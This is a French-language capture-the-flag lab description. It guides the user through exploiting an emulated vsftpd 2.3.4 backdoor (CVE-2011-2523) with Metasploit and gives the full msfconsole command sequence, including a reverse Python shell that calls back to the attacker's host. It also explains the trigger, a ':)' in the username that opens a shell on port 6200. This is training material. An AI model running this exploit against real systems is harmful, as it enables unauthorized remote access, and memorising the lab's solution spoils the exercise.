Lancez l'instance ci-dessus : elle fait tourner un service FTP vulnérable à la porte dérobée vsftpd 2.3.4
(CVE-2011-2523), celle du tutoriel du jeu.

- Hôte de la cible (une fois l'instance lancée) : `{{ box.main.host }}`
- Port 21 : service FTP (banner `vsFTPd 2.3.4`)
- Port 6200 : ouvert par la porte dérobée après son déclenchement

Depuis votre terminal (xterm, même réseau que l'instance) :

```
$ msfconsole
msf6 > search vsftpd 2.3.4
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS {{ box.main.host }}
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set PAYLOAD cmd/unix/reverse_python
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST eth0
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > exploit
```

Le payload par défaut de ce module (`show payloads` pour voir les autres) demande des outils absents de la cible : avec
`cmd/unix/reverse_python`, c'est Python — déjà présent — qui ouvre la connexion de retour. `LHOST eth0` prend
automatiquement l'adresse de votre propre terminal sur le réseau : pas besoin de la chercher à la main.

Une fois le shell obtenu, le flag est dans le dossier personnel de l'utilisateur connecté.

**Ce que fait vraiment cette cible** : plutôt qu'un vrai vsftpd 2.3.4 d'origine (binaire ancien, difficile à faire tourner
de façon reproductible et porteur d'autres défauts sans intérêt ici), le conteneur reproduit uniquement le comportement
exploité par le module Metasploit : une bannière `220 (vsFTPd 2.3.4)`, puis l'ouverture d'un interpréteur de commandes sur
le port 6200 quand le nom d'utilisateur envoyé contient `:)`. Le module `vsftpd_234_backdoor` fonctionne donc normalement
contre elle, sans qu'il soit nécessaire de faire tourner le code historique.
